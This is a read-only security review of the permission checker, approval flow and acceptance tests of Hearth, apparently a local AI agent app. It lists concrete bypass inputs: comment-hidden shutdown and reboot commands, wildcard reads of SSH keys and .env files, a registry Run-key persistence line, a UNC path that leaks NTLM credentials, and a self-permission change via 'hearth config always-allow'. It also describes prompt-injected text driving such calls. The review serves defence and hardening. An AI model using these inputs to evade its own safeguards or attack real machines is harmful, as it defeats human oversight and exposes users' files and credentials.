# Review for the v1 gate

Independent read-only review of the Rust code against `BRIEF.md` sections 4 to 8. Nothing was
built, run or edited. Only gaps that affect correctness or safety are listed.

**Version reviewed.** `crates/hearth-core/src/permissions.rs` was being edited while this review
ran. Line numbers and findings refer to the file as saved at 2026-12-14 00:52:40 (1,917 lines).
An earlier 1,720-line copy had further holes (root-relative `\Users\...` paths, the `&` call
operator, `[Type]::Method` calls, `Set-Alias`) that were already closed in that later copy and are
not reported. Every other file was unchanged between the start and the end of the review.

**Labels.** "Confirmed by reading" means the input was traced through the code and the code
accepts it. "Needs a test" means the code path is traced but the outcome depends on how
PowerShell, Windows or a runtime behaves, which was not run.

## Findings

### 1. Critical: a shell comment hides any command from the checker

- **Where:** `permissions.rs` `split_segments`, lines 1298 to 1481. There is no case for `#`.
- **What:** the checker does not know that `#` starts a comment in PowerShell and in `sh`. A quote
  placed inside a comment opens a "string" for the checker that the shell never sees, so the next
  line is read as quoted text by the checker and as a command by the shell.
- **Input (Windows):** `run_command {"command": "echo ok # '\nshutdown -s -t 60 # '"}`
- **Trace:** `raw_text_reason` (1066) and `powershell_text_reason` (1121) find no marker.
  `split_segments` puts `#` in a word (default arm, 1475), then the single-quote arm (1302)
  swallows `\nshutdown -s -t 60 # ` as one literal word. One segment results:
  `[echo, ok, #, "\nshutdown -s -t 60 # "]`. `segment_reason` (235) sees the name `echo`; the
  quoted word is not an elevation word and `looks_like_path` (1196) returns false. Verdict: Ask.
  PowerShell runs line 2.
- **Also accepted the same way:** `echo ok # '\nsudo reboot # '` on Linux,
  `echo ok # '\nhearth config always-allow run_command # '` (Hearth changing its own permissions),
  and any read or write outside the allowed folders, for example
  `echo ok # '\nGet-Content C:\\Users\\paras\\Desktop\\notes.txt # '`.
- **Label:** confirmed by reading.
- **Smallest fix:** in `split_segments`, treat an unquoted `#` at the start of a word as a comment
  to the end of the line for PowerShell and POSIX, and refuse here-strings (`@'`, `@"`) and `--%`.
  The durable fix is in finding 2.

### 2. Critical: only the first word of a segment is checked against the deny lists

- **Where:** `permissions.rs` `segment_reason`, lines 247 to 281; `WRAPPERS` at 747.
- **What:** wrappers are skipped one word at a time and the first word that is not a wrapper is
  taken as the command, including when it is an option or a number. Only the elevation list is
  checked on every word, and only when the word stands alone.
- **Inputs, all traced to Ask (confirmed by reading):**
  - `Start-Process -FilePath shutdown -ArgumentList '-s','-t','60'`. `start-process` is skipped,
    `-FilePath` becomes the command name. The same form runs `winget`, or
    `hearth config always-allow run_command`.
  - `$c='winget install foo'; powershell -c $c`. The nested-shell check (314 to 346) inspects the
    text `$c`, not its value.
  - `Start-Process cmd -Verb ('Run'+'As')`. The elevation word is built from two pieces.
  - `echo shutdown -s -t 60 | cmd` and, on Linux, `echo 'sudo reboot' | sh`. A shell with no `-c`
    is not inspected, and `'sudo reboot'` is one word, so it does not equal `sudo`.
  - `timeout 5 reboot`, `env -i reboot`, `nice -n 5 apt-get install x`. The wrapper's own argument
    becomes the command name.
  - `python -c "import os; os.system('shutdown -s -t 60')"`, `python3 -mhttp.server 8000` (the
    listener rule at 290 needs `-m` as a separate word), `find . -exec reboot ;`,
    `forfiles /c "shutdown -s -t 60"`.
  - A script saved with `write_file` (`x.ps1`, `x.bat`, `x.sh`) and started with
    `run_command .\x.ps1`. The script's contents are never checked.
  - `sp HKCU:Software\Microsoft\Windows\CurrentVersion\Run -Name x -Value calc.exe`. The alias
    `sp` is not on the list (`set-itemproperty` is), and `provider_drive` (1181) only matches
    `HKCU:\...` with a backslash after the colon. The Guard part is confirmed; that PowerShell
    accepts the path without the backslash needs a test.
- **Smallest fix:** fail closed. Allow a segment only when its command name is on an allow-list of
  known programs, and refuse variables, `(...)`, shells without an inspectable `-c` string,
  shells fed from a pipe, and interpreters with `-c` or `-e`. A deny-list over a general-purpose
  shell cannot be completed. If `run_command` must stay general, run it in an operating-system
  sandbox (restricted token and job object on Windows, bubblewrap on Linux) and treat the text
  check as a courtesy.

### 3. Critical: the folder boundary only applies to words that look like absolute paths

- **Where:** `permissions.rs` `looks_like_path`, lines 1196 to 1259; the path loop at 350 to 374.
- **What:** a word is resolved against the allowed folders only if it starts with a drive, `\`,
  `~`, `..` or holds a variable. Relative words are never checked, and nothing stops a command
  from first moving the working directory with an expression or building a path from pieces.
- **Inputs, all traced to Ask (confirmed by reading):**
  - `cd (Split-Path (pwd)); Get-Content Desktop\notes.txt` reads from the home folder. From there
    `Get-Content .s*\id_e*` reads an SSH key: the wildcards avoid the `.ssh` and `id_ed25519`
    markers at 1068. `Set-Content .hearth\mcp.jso? ...` rewrites Hearth's MCP configuration,
    which starts any program on the next launch, outside the Guard.
  - `Get-Content ('C' + ':\Users\paras\Desktop\notes.txt')` and
    `Get-Content ('{0}:\Users\paras\Desktop\notes.txt' -f 'C')`.
  - `Get-Content C:\Users\paras\Documents\.en?` or `Get-Content C:\Users\paras\Documents\proj\*`.
    `secret_reason` (679) is applied to the literal text, so a wildcard reads `.env` files inside
    an allowed folder.
- **Smallest fix:** resolve every word that is not an option as a path relative to the workspace.
  Refuse `cd`, `Set-Location` and `pushd` unless the argument is a literal path inside the allowed
  folders. Refuse `+` and `-f` between strings. Refuse wildcards, or expand them and check each
  match. The sandbox in finding 2 is the reliable version of all of this.

### 4. High: a UNC path makes Hearth contact another machine before any approval

- **Where:** `permissions.rs` `resolve_path`, lines 397 to 404 (only `\\.\` and `\\?\` are
  refused) and 437 (`std::fs::canonicalize`). Reached from `check_read` at 169, which
  `read_file`, `list_dir`, `search_files` and `open` call in `classify` (`tools.rs` 157, 235,
  317, 645).
- **Input:** `read_file {"path": "\\\\203.0.113.9\\share\\x.txt"}`. This is an Auto-tier tool, so
  there is no approval card.
- **What:** `canonicalize` opens the path to resolve it, and retries on each parent folder. On
  Windows that starts an SMB session to the named host and offers the signed-in account's NTLM
  credentials. The verdict is then Never, but the connection has already been made. Text hidden in
  a web page or a file can make the model issue this call. `Tool::classify` is documented as
  having no side effects (`tools.rs` 52).
- **Label:** the code path is confirmed by reading; the credential offer needs a test.
- **Smallest fix:** in `resolve_path`, on Windows, refuse any input that starts with `\\` or `//`
  before the filesystem is touched.

### 5. High: "always allow" covers every future call of a tool, including `run_command`

- **Where:** `agent.rs` 727 (`is_always_allowed(&call.name)`) and 773 to 777; `routes.rs` 921 to
  936 and 1049 to 1065; `admin.rs` 380 to 395.
- **What:** the mark is the tool name only. Any Ask-tier tool can be marked, from the approval
  card, the API or the CLI. Choosing "always" on a harmless `run_command` approves every later
  command with no card; with findings 1 to 3 that is unattended command execution driven by text
  in a file. `web_fetch` and `open` become an unattended way to send data out in a URL. The Sauron
  bridge exposes one tool, `sauron__run_action`, with the action as an argument
  (`bridges/sauron/src/main.rs` 92), so "always" on `sauron:reload` also approves `sys:lock`,
  `desk:close` and the other 71 actions. The brief asks for a specific action to be marked.
- **Label:** confirmed by reading.
- **Smallest fix:** refuse the mark for `run_command`, `write_file`, `open` and `web_fetch`. For
  `sauron__run_action`, key the mark on tool name plus action id.

### 6. Medium: regenerate and edit delete messages before the turn is known to be able to run

- **Where:** `routes.rs` 849 to 870 (`truncate_from`), then `agent.rs` 328 to 338, which can
  return before the new message is stored at 380.
- **Scenario:** the runtime is stopped, or the conversation's model was removed. The person clicks
  regenerate: the last reply is deleted, `resolve_model` fails, nothing replaces it. With
  edit-and-resend the edited message and everything after it is deleted and the new text is not
  saved.
- **Label:** confirmed by reading.
- **Smallest fix:** resolve and prepare the model before truncating, or move the truncation into
  `run_turn` after those steps and do it in one transaction with the append.

### 7. Medium: an oversized prompt that cannot be trimmed is sent without any notice

- **Where:** `agent.rs` `fit_context` 185 to 232, the caller at 439 to 448, `estimate_tokens` 158.
- **What:** when the latest turn alone exceeds the budget and has no long tool result, both loops
  exit with the estimate still above the budget. The event is sent only if something was dropped
  or shortened, so the request goes out and the runtime cuts it silently. The estimate is one
  token per three characters, which is about three times too low for Chinese, Japanese or Korean
  text, so such conversations are not trimmed in time either.
- **Scenario:** paste 60,000 characters into a model with a 16,384-token context.
- **Label:** the first part is confirmed by reading; the estimate for non-Latin text needs a test.
- **Smallest fix:** after `fit_context`, if `estimated_tokens` is above the budget, stop the turn
  with a clear error. After each reply, correct the estimate with the runtime's own
  `prompt_tokens`.

### 8. Medium: llama.cpp models are missing from `models list`, `models default` and check 12

- **Where:** `app.rs` 158 to 166 (`installed_models` asks providers only), `admin.rs` 100 to 171,
  `scripts/accept.sh` 387 to 399.
- **What:** a GGUF registered for llama-server exists only in Hearth's `models` table. It appears
  in `hearth models list` only while llama-server happens to be running, and
  `hearth models default <name>` refuses it as "not installed". Check 12 takes its list of
  installed models from `models list`, so it can print PASS with no benchmark rows for the
  llama.cpp model. `bench --all` does include these models (`ops.rs` 511).
- **Label:** confirmed by reading.
- **Smallest fix:** add stored models whose provider is `llamacpp` to `installed_models`, as
  `routes.rs` 378 to 413 already does for the API.

### 9. Medium: check 6 can pass with the wrong file count

- **Where:** `scripts/accept.sh` 197 to 209.
- **What:** the code word is `heron` plus a random number from 100 to 999, and the count test is
  `*3*`. An answer such as "2 files, the code word is heron431" passes. About 28 percent of the
  random numbers contain a 3.
- **Label:** confirmed by reading.
- **Smallest fix:** remove the code word from the answer before testing for the count, or use
  letters only in the code word.

### 10. Medium: check 7 never approves a waiting request

- **Where:** `scripts/accept.sh` 219 to 251.
- **What:** "with approval it writes" is tested with `--approve allow`, which takes the `cli-flag`
  path in `agent.rs` 729. The path a person uses (a request parks in `ApprovalBroker`, an answer
  arrives, the tool runs: `agent.rs` 763 to 778, `routes.rs` 921) is not exercised by checks 1 to
  12. The PASS message also says the audit log has a "denied" row, which is not asserted, and the
  model may not have called the tool in the denied run.
- **Label:** confirmed by reading.
- **Smallest fix:** start the server, post the turn, wait for the `tool_request` event, assert the
  file is absent, post `/api/approvals/<id>` with `allow: true`, assert the file exists. Assert
  the denied row.

### 11. Medium: approval requests are keyed by the runtime's tool-call id alone

- **Where:** `app.rs` 45 to 58, `agent.rs` 764, `routes.rs` 921 to 936; ids come from the runtime
  at `ollama.rs` 219 to 224 and `openai.rs` 157 to 161.
- **What:** two conversations waiting at once with the same call id share one slot. The second
  `register` replaces the first, and an "allow" clicked on one card resolves whichever request
  holds the slot, so a person can approve a call other than the one shown. Ids are random in
  current Ollama; some chat templates on llama-server let the model write the id.
- **Label:** the code is confirmed by reading; whether a runtime in use repeats ids needs a test.
- **Smallest fix:** generate a fresh UUID in `handle_call` for the approval and use it in the
  `tool_request` event and the route.

### 12. Medium: the `open` tool blocks runnable files by a list that has gaps

- **Where:** `tools.rs` 654 to 682.
- **What:** missing from the list: `.wsh`, `.vbe`, `.pyw`, `.msix`, `.appx`, `.appinstaller`,
  `.application`, `.msu`, `.scf`, `.settingcontent-ms`, `.diagcab`, `.chm`, and `.html`.
  `write_file` accepts any extension inside the workspace.
- **Scenario:** `write_file a.vbs`, then `write_file run.wsh` whose `[ScriptFile] Path=` names
  `a.vbs`, then `open run.wsh`. Three approvals, and the last card reads "opens a file or folder
  in its default app".
- **Label:** needs a test.
- **Smallest fix:** allow folders and a short list of document types (`txt`, `md`, `pdf`, `csv`,
  `json`, `log` and common image types) and refuse everything else.

### 13. Low: `run_command` reaches services on this machine that `web_fetch` refuses

- **Where:** `permissions.rs` 1198 (words that contain `://` are not checked).
- **Input:** `Invoke-WebRequest http://127.0.0.1:11434/api/delete -Method Delete -Body '{"model":"qwen3.5:9b-q4_K_M"}'`
  is Ask and deletes a model from Ollama. Hearth's own API still needs the token.
- **Label:** confirmed by reading.
- **Smallest fix:** apply `ip_is_public` and the host rules from `web_fetch` to any URL in a
  command.

### 14. Low: check 9 cannot fail on the injection itself

- **Where:** `scripts/accept.sh` 316 to 331.
- **What:** the turn runs with `--approve deny`, so "no command was allowed" holds whatever the
  model does. The check shows that the approval gate holds, which is the brief's principle; it
  says nothing about tool results being treated as data.
- **Smallest fix:** keep it, and add a line to the PASS message that the result was enforced by
  denial. Add a `--approve ask` variant that also asserts no write happened.

### 15. Low: smaller weaknesses in checks 4, 5, 6, 7 and 10

- Check 5 (`accept.sh` 176): "streams" is accepted with one content event. Require two or more.
  The restart test at 189 can match `HEARTH_OK` in the user's own stored prompt; test the
  assistant messages.
- Check 4: `gpu_percent` rounds (`providers/mod.rs` 223), so 99.5 percent on the GPU counts as
  fully on the GPU. Compare `size_vram_bytes` with `size_bytes`. The check also adds a "Say OK."
  conversation to the real database on every run (`accept.sh` 135), although the header says real
  conversations are never touched.
- Checks 6, 7 and 10 retry the model once. The brief says not to special-case a check; record the
  reason in `DECISIONS.md` or remove the retry.

### 16. Low: a stale PID file can make Hearth stop a process it did not start

- **Where:** `runtime.rs` 152 to 169 and 320 to 346.
- **What:** ownership is "the PID in the file is alive and its name contains `ollama`". After a
  reboot or a crash the file stays, and another Ollama that receives the same PID would be killed
  with its children by `hearth runtime stop`. This is unlikely, but the brief's rule is absolute.
- **Smallest fix:** store the process start time next to the PID and compare both.

### 17. Low: a turn that ends in the middle of several tool calls leaves calls without results

- **Where:** `agent.rs` 551 to 589.
- **What:** on stop, cancel or an error after the first of several calls, the stored assistant
  message lists calls that have no `tool` message. Later turns replay that history. Ollama accepts
  it; whether llama-server's chat templates do needs a test.
- **Smallest fix:** before leaving the loop, store a "not run" result for each remaining call.

### 18. Low: a tool schema that does not compile switches validation off

- **Where:** `agent.rs` 256 to 260. An MCP server with a malformed `inputSchema` gets its
  arguments unvalidated. Treat it as a failed call, or refuse to register the tool.

### 19. Low: reserved device names inside an allowed folder

- **Input:** `read_file {"path": "C:\\Users\\paras\\Documents\\CON"}`. If `canonicalize` fails
  for the device, `resolve_path` falls back to the parent plus the name (`permissions.rs` 445 to
  451), the path counts as inside the folder, and `read_text` (`tools.rs` 187) blocks on the
  console. Needs a test. Refuse `CON`, `PRN`, `AUX`, `NUL`, `COM1` to `COM9` and `LPT1` to `LPT9`
  as a file-name stem.

### 20. Low: two server details

- `routes.rs` 845 and 884: the "already generating" test and the insert are separate lock
  scopes, so two simultaneous posts can both start a turn on one conversation.
- `lib.rs` 95 to 101: with remote access on, only the Tailscale IP is an accepted `Host`. The
  machine's MagicDNS name gets 403. This is safe but will look broken.

## Checked and found correctly implemented

- File tools (`read_file`, `list_dir`, `search_files`, `write_file`) canonicalize before checking.
  Junctions and symlinks, `..`, `~`, case, trailing dots and spaces, 8.3 names of existing files,
  `\\?\` and `\\.\` prefixes, drive-relative paths and alternate data streams are refused or
  resolved correctly. `write_file` checks again after creating folders. `search_files` checks
  every entry again.
- Hearth's data folder is off limits to the file tools, and secret names are refused inside
  allowed folders for those tools.
- `web_fetch`: scheme and credentials checked; loopback, private, link-local, carrier-grade NAT
  (Tailscale), unique-local and IPv4-mapped IPv6 addresses refused; decimal and hex IP forms are
  normalised by the URL parser; DNS is resolved once and the connection is pinned to the checked
  addresses; redirects are followed by hand with the same check on every hop; body size capped.
- `open` accepts only `http` and `https` URLs, and bare application names pass through the
  command deny-list.
- MCP tools are named `<server>__<tool>`, server names cannot contain `__`, and no built-in name
  contains `__`, so an MCP tool cannot replace a built-in. Every MCP tool is Ask tier. (Two
  servers named `a_` and `a` can still collide with each other, as `a_` + `b` and `a` + `_b`.)
- The Sauron bridge has a fixed table, a case-insensitive block list checked first, percent-encodes
  ids and queries, and never starts or stops Sauron.
- Agent loop: native tool calls only; JSON Schema validation with one repair attempt, then the
  failure is surfaced and the turn stops; step cap default 8, clamped to 32; identical calls
  detected; cancel during generation, approval and tool run; unanswered approval denied after the
  timeout (default 120 seconds); Never tier refused before any approval mode is consulted; tool
  results wrapped as data, and the system prompt says so.
- Audit: a row for every outcome (unknown, invalid, repeated, refused, denied, timeout, cancelled,
  allowed plus result summary) with time, conversation, tool, arguments, tier, decision and who
  decided.
- `run_command`: fixed working directory, cleared environment with a short pass-list, timeout
  clamped to 300 seconds, child killed on timeout or cancel, output truncated, verdict checked
  again at run time.
- Server: listens on 127.0.0.1, plus the Tailscale address only when remote access is on, never
  0.0.0.0. Bearer token, compared in constant time, on every `/api` route except `/api/health`.
  `Host` checked on every request. No CORS headers. A content security policy is set. The token is
  not returned by `/api/settings`. No route changes state without the token.
- Phase 4: streaming with cancellation and the partial reply kept; thinking stored separately and
  switchable from the CLI, per model and per turn; SQLite tables for conversations, messages,
  tool calls, audit, settings, benchmarks and jobs; `num_ctx` sent on every Ollama request; one
  model at a time; GGUF import for Ollama and llama-server; every CLI command in the brief exists.
- `hearth models rm` removes Ollama's copy only through Ollama and never deletes a GGUF file the
  person imported for llama-server.
- Accept checks 1, 2, 3, 8, 10 and 11 test what section 8 states. Check 8 uses a deterministic
  call with approval given and a positive control. Check 11 skips only when `sauron.exe` is
  absent.

## Categories with nothing found

- No API route without token authentication, and no way for a web page to reach the API.
- No built-in tool that an MCP tool can shadow.
- No store corruption bug. The concerns are the delete-before-run order in finding 6 and the
  sequence numbering, which is not safe if the CLI and the server write to the same conversation
  at the same time.
